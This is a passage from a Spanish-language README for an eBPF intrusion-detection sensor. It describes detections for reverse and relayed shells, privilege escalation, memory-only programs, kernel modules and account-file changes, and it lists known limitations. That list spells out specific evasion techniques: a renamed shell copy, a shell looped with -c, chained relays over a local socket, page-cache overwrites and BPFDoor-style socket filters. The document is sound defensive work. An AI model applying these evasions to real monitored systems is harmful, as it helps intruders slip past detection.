El otro lado también se mide. Una [suite benigna](docs/benign.md) de 24 escenarios de trabajo cotidiano corre junto al sensor: un inicio de sesión por ssh, órdenes por ssh con y sin terminal, scp, rsync, git y ansible sobre ssh, `curl | sh`, un clonado y una compilación como los hace un trabajo de CI, `make -j`, `npm install`, tmux, programas con el bit set-user-ID y espacios de nombres de usuario, servicios hechos con socat y rsync, construir y entrar en contenedores con Docker, un programa que se compila en un directorio temporal y se corre desde ahí, un demonio que se vuelve a ejecutar a sí mismo después de una actualización, y un programa que corre una copia de sí mismo desde memoria como hace un runtime de contenedores. No se levanta nada sobre ninguno una vez que sshd, un servicio arrancado como los arranca inetd, un chequeo de salud que bash hace por sí mismo y el programa que se copia a sí mismo tienen sus excepciones: sshd le entrega cada conexión a un programa como su entrada estándar y maneja la shell de un inicio de sesión desde esa conexión, que son justo las dos formas que buscan las detecciones.

## Hacia dónde va

| Detección | Qué se comprueba | Estado |
| --- | --- | --- |
| Shell directa | En cada exec y fork, y para lo que ya estaba corriendo: si la entrada, la salida o el error estándar son un socket de red, se llame como se llame el binario | **detecta** (R1) |
| Shell retransmitida | Para una shell o un intérprete arrancado para leer órdenes de una tubería, FIFO, socketpair o pty: quién tiene el otro extremo de lo que lee y de lo que escribe, y si ese proceso tiene una conexión de red | **detecta** (R2) |
| Root sin camino legítimo | Cuando un proceso recibe credenciales nuevas: un id de usuario que pasa a 0, una capacidad que no estaba permitida, o un espacio de nombres de usuario que se deja por uno menos profundo, sin que lo permitieran ni las credenciales anteriores ni el exec de un binario setuid de root | **detecta** (P1) |
| Integridad de credenciales | Cuando un proceso crea otro, recibe credenciales nuevas o termina: si tiene las últimas credenciales que el kernel le instaló, o si alguien escribió encima | **detecta** (P2) |
| Código ajeno con privilegios recibidos | Para cada archivo del que un proceso ejecuta código mientras tiene privilegios que le dio un programa setuid, o uno con capacidades: si el archivo es de alguien que no es root, o si alguien más puede escribirlo | **detecta** (P3) |
| Programa no confiable | Cuando la ejecución de un programa vuelve root a un proceso, o le da una capacidad que lleva a serlo: si el programa, o su directorio, es de alguien que no es root, o si cualquiera puede escribir ahí | **detecta** (P4) |
| Auxiliar inesperado | Para cada programa que el kernel arranca por su cuenta: si es uno de los que tenía configurados, y si solo root controla el archivo | **detecta** (P5) |
| Programa sin nombre | En cada exec: si el archivo que corre tiene un nombre en algún directorio, o si solo está en memoria, fue borrado o nunca tuvo uno | **detecta** (X1) |
| Módulo ajeno | Cuando el kernel acepta un módulo: si tiene algo contra él, y si lo leyó de un archivo de root que se guarda con los módulos del kernel en marcha | **detecta** (K1) |
| Programa de kernel | Cuando el kernel acepta un programa BPF: si su tipo es de los que ven solo un socket o un grupo de control, o de los que ven toda la máquina | **detecta** (K2) |
| Cambio de cuentas | Cuando cambia un archivo que dice quién puede iniciar sesión o quién puede volverse root: si fue root, con un programa de root, dándole el nombre a un archivo nuevo, y con el bloqueo de las cuentas tomado | **detecta** (A1) |

El sensor informa, y hay una cosa que además puede impedir. Con `run -block` el kernel rechaza la ejecución que la primera detección considera crítica, una shell cuya entrada y salida estándar son una conexión, antes de que la shell corra. Está apagado mientras no se pida, necesita el módulo de seguridad de BPF, y no rechaza nada que la detección no hubiera considerado crítico. Eso incluye las pocas cosas inofensivas que la detección considera críticas, como un script leído por dash que le da a un programa una conexión. Lo que impide y lo que no está medido en [la matriz de evasión](docs/evasion.md#refusing-the-shell); los motivos están en el [ADR 0023](docs/adr/0023-a-shell-on-a-connection-can-be-refused-before-it-runs.md).

Cada detección tiene [una ficha](docs/detections/README.md) con lo que mira, lo que se le escapa, cómo probarla y qué hacer ante una alerta. Junto a ellas: un [modelo de amenazas](docs/threat-model.md); la [matriz de evasión](docs/evasion.md), que crece con cada una; una [comparación con Falco, Tetragon y Tracee](docs/comparison.md) sobre el mismo conjunto de ataques; los exploits públicos de [dos vulnerabilidades reales](docs/cve.md), en `sudo` y en glibc, ambos detectados en los seis kernels; y [lo que cuesta](docs/performance.md): unos 50 µs por cada programa que arranca, y alrededor de un 1 % más de tiempo al compilar C.

## Limitaciones hoy

- Un servicio que recibe a propósito una conexión como sus descriptores estándar, como hace inetd, levanta una alerta hasta que se le escribe una [excepción](docs/exceptions.md), y lo mismo un programa que a propósito maneja una shell desde una conexión. sshd es las dos cosas, y necesita tres; [el archivo de ejemplo](examples/exceptions.yaml) las trae.
- Una excepción toma la identidad de un programa cuando arranca el sensor. Después de que una actualización reemplaza el programa hay que reiniciar el sensor. Un programa que está dentro de un contenedor se nombra por [el archivo de la capa de su imagen](docs/exceptions.md#programs-inside-containers), y una versión nueva de la imagen necesita una entrada nueva.
- Una shell retransmitida se busca entre los programas con el nombre o el tamaño de una shell o de un intérprete que se arrancaron para leer órdenes de la entrada estándar. Una copia de la shell con otro nombre y un byte de más, una shell a la que se le da un bucle con `-c`, y dos retransmisores en fila unidos por un socket local la esquivan; dos técnicas del corpus miden las dos últimas. [docs/evasion.md](docs/evasion.md#the-relayed-shell)
- Una shell retransmitida se encuentra cuando el kernel responde quién tiene su otro extremo, no en el instante en que arranca: unos milisegundos después cuando el retransmisor ya está conectado, hasta un minuto y medio después cuando se conecta mucho más tarde y la shell no crea ningún proceso. Una que para entonces ya no está no se encuentra.
- Preguntarle al kernel es recorrer todos los archivos abiertos de la máquina: 28 ms en una con 100 000 archivos abiertos, medido en una máquina virtual. El sensor pregunta como mucho cinco veces por segundo, y unas trece veces por minuto cuando no está arrancando ninguna shell.
- Lo que el kernel tiene configurado para arrancar por su cuenta se lee cuando arranca el sensor. Después de un cambio de `core_pattern`, como el que hace la instalación de un gestor de fallos, hay que volver a arrancar el sensor. [docs/evasion.md](docs/evasion.md#the-unexpected-helper)
- Un exploit que cambia un programa de root en la caché de páginas no se ve: ahí todos los cambios de credenciales son de los que el kernel permite. Uno que escribe encima de sus propias credenciales en la memoria del kernel se ve cuando crea un proceso, ejecuta un programa o termina, no en el instante en que lo hace. [docs/evasion.md](docs/evasion.md#the-unearned-privilege)
- Un programa se informa por no tener nombre, no por dónde está. Uno en `/tmp` o en `/dev/shm` que tiene nombre no levanta nada, y tampoco un script que un intérprete lee desde memoria, el cargador dinámico al que se le pide cargar un archivo desde memoria, ni un archivo que se borra una vez que su programa corre. Un programa que corre una copia de sí mismo desde memoria, como hace runc sin root, levanta una alerta `low` hasta que una excepción lo nombra. [docs/evasion.md](docs/evasion.md#the-nameless-program)
- El código en el kernel se informa cuando se carga, y por lo que el kernel dice de él. En un kernel que no verifica firmas, un módulo que dice haberse compilado con el kernel, en un archivo de root donde se guardan los módulos, no levanta nada. Un filtro de socket clásico, como el que usa BPFDoor, no es una carga y no se ve, y no se mira dónde se engancha un programa BPF. Toda herramienta que traza el kernel levanta una alerta `medium` hasta que una excepción la nombra. Lo que se cargó antes de que arrancara el sensor no se informa. [docs/evasion.md](docs/evasion.md#code-in-the-kernel)
- Un cambio en los archivos de las cuentas se juzga por quién lo hizo y cómo, y el archivo nunca se lee. Root en una terminal que añade un segundo root con `useradd` no levanta nada, y una regla movida a `sudoers.d` es solo `low`, igual que `visudo`. No se miran el `authorized_keys` de root, `/etc/pam.d` ni las reglas de polkit. Una herramienta que escribe `/etc/passwd` por su cuenta y no toma el bloqueo levanta una alerta `medium` hasta que una excepción la nombra. Un `/etc` que es un montaje propio no se reconoce. [docs/evasion.md](docs/evasion.md#the-files-of-the-accounts)
- El código ajeno se ve cuando está en un archivo: una biblioteca, un programa o un script que se ejecuta. El código máquina inyectado en un proceso, y un script que un intérprete abre por su cuenta, no se ven. [docs/evasion.md](docs/evasion.md#the-foreign-code)
- La ruta de una ejecución es la que se le pasó a `execve`, así que puede ser relativa; el archivo que de verdad se ejecuta se identifica por dispositivo e inodo. Los argumentos se cortan a 512 bytes y las rutas a 255, y el corte queda marcado.
- Los argumentos de los procesos que ya estaban corriendo cuando arrancó el sensor se leen de `/proc`, donde el propio proceso puede reescribirlos, y solo sus primeros 512 bytes.
- Los descriptores 0, 1 y 2 se leen cuando se crea un proceso, cuando ejecuta y cuando arranca el sensor. Uno que cambia en medio no se ve hasta el siguiente de esos momentos, así que un programa que pone un socket en sus propios descriptores y nunca crea un proceso no se detecta hasta que ejecuta su primer programa. [docs/evasion.md](docs/evasion.md)
- `run -block` detiene la shell y no al atacante. Una shell que ya tiene la conexión conserva sus órdenes internas, una copia de la shell con otro nombre se reporta y no se rechaza, una shell retransmitida no se rechaza, y BusyBox tampoco. Un programa que una excepción nombra no se rechaza nunca, corra donde corra. [docs/evasion.md](docs/evasion.md#refusing-the-shell)
- `run -block` puede rechazar un script que no es un ataque. Un script que le da a un programa una conexión como entrada y salida, `programa <&3 >&3`, se rechaza cuando lo lee dash, que es el `sh` de Debian y Ubuntu: dash toma la conexión él mismo por un momento, y la detección lo considera crítico con `-block` o sin él. El script recibe el estado 126 y la alerta nombra el programa. Una excepción que nombre el programa lo deja correr. [docs/detections/R1-direct-shell.md](docs/detections/R1-direct-shell.md#refusing-the-shell)
- `run -block` necesita un kernel con el módulo de seguridad de BPF activo (`bpf` en `/sys/kernel/security/lsm`), que Ubuntu, entre otras, no trae así por defecto. Sin él el sensor no arranca con `-block`, y dice por qué. Mientras el sensor está detenido no se rechaza nada.
- Los dos extremos de un socket se reportan solo para IPv4 e IPv6. Cualquier otro socket se reporta por su familia.
- El contexto de contenedor sale de la jerarquía unificada de grupos de control (cgroup v2). En una máquina que solo usa las jerarquías antiguas un proceso no queda unido a su contenedor.
- Un proceso se une a su contenedor, y a su pod, por el nombre de su grupo de control, que lo elige quien pueda crear grupos, y los nombres de un linaje los eligen los propios procesos. Ambos dicen dónde mirar; ninguno es una prueba.
- En Kubernetes el espacio de nombres, el nombre de un pod y el nombre de un contenedor se leen de los directorios donde el kubelet guarda los registros. Root en el nodo puede inventarlos, y también un pod que pueda escribir en `/var/log` del nodo. Una shell en el primer instante de un contenedor puede salir con su pod y sin el nombre del contenedor. Se probó con k3s y containerd en un nodo, y con nada más. [docs/kubernetes.md](docs/kubernetes.md#the-alerts)
- Un proceso al que mueven a otro grupo de control y que después no ejecuta nada conserva su grupo anterior en la tabla.
- Hay que ejecutarlo en el espacio de nombres de pid del host: los identificadores de proceso son los del espacio inicial, y las rutas de los procesos que ya estaban corriendo se leen de `/proc`.
- Solo x86-64 y arm64, y el kernel debe exponer BTF. En arm64 el kernel debe ser 6.4 o superior y estar compilado con `CONFIG_DYNAMIC_FTRACE_WITH_DIRECT_CALLS`, las máquinas virtuales de las pruebas no son de arm64, y lo que regala privilegios en el laboratorio no se compila allí, así que las escaladas nunca se corrieron en él. [Lo que se midió en arm64](#arm64)
- Un atacante que ya es root puede detener el sensor o desenganchar sus programas. Es un sensor, no una garantía.

## Desarrollo

```console
$ make test                  # pruebas unitarias, sin privilegios
$ make test-vm KERNEL=6.12   # carga y ejercita los programas del kernel en una VM
$ make test-vm-arm64 KERNEL=6.6   # una parte de ellas en un kernel de arm64 emulado
$ make lab KERNEL=6.12       # corre el corpus de ataques, las escaladas, las cargas y las ediciones contra el sensor en una VM
$ make generate              # reconstruye el objeto del kernel tras tocar bpf/
$ make lint
```

`make test-vm` usa [vimto](https://github.com/go-vimto/vimto) y QEMU para arrancar el kernel pedido sobre el sistema de archivos del host; con KVM una corrida tarda unos segundos. `make generate` y la comprobación de formato de C corren dentro de la imagen de `build/`, así que solo necesitan Docker. Mira [CONTRIBUTING.md](CONTRIBUTING.md).

## Uso responsable

Corre herramientas de ataque solo en máquinas virtuales desechables que sean tuyas, y corre el sensor solo en sistemas que estás autorizado a vigilar. Acceder a sistemas o interceptarlos sin permiso es delito en casi todas partes; en Colombia, la Ley 1273 de 2009.

## Licencia

El espacio de usuario está bajo [Apache-2.0](LICENSE). Los programas eBPF de `bpf/` tienen doble licencia `GPL-2.0-only OR BSD-2-Clause`, porque el kernel solo deja que programas compatibles con la GPL llamen a los helpers que necesitan. El módulo de kernel del laboratorio, en `test/labmodule/src`, es `GPL-2.0-only`. Las cabeceras de `bpf/include` y `bpf/vmlinux` vienen de otros proyectos y conservan sus propias licencias. [ADR 0004](docs/adr/0004-licensing.md)
